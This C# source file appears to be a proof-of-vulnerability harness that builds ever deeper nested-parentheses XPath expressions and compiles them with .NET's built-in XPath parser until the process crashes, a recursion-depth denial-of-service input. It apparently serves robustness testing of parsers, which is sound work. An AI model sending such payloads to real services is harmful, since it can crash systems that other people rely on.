// PoV — System.Xml.Xsl / XPath (runtime built-in), nested-parens XPath compile. Uses the shared NuGet
// harness (ttt/nuget/Ttt.PovRunner): generate g(n), consume, one line per level until the consumer dies
// or the watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// An XPath expression with n nested parentheses `(((1)))`, compiled by XPathExpression.Compile. The
// expression parser (internal to System.Private.Xml) descends once per nested paren. Ported from the
// mvn saxon-he nested-parens instance (identical payload); the engine is a runtime built-in.
using System.Text;
using System.Xml.XPath;
using Ttt.PovRunner;

// `(` repeated n times, then `1`, then `)` repeated n times.
static byte[] Generate(int level)
{
    var n = Math.Max(1, level);
    var sb = new StringBuilder();
    sb.Append('(', n);
    sb.Append('1');
    sb.Append(')', n);
    return Encoding.UTF8.GetBytes(sb.ToString());
}

static void Consume(byte[] data)
{
    // Compiling the XPath expression parses the nested parentheses.
    _ = XPathExpression.Compile(Encoding.UTF8.GetString(data));
}

return BoundedRunner.Run(args, Generate, Consume, "nested-parens-{0}.xpath");
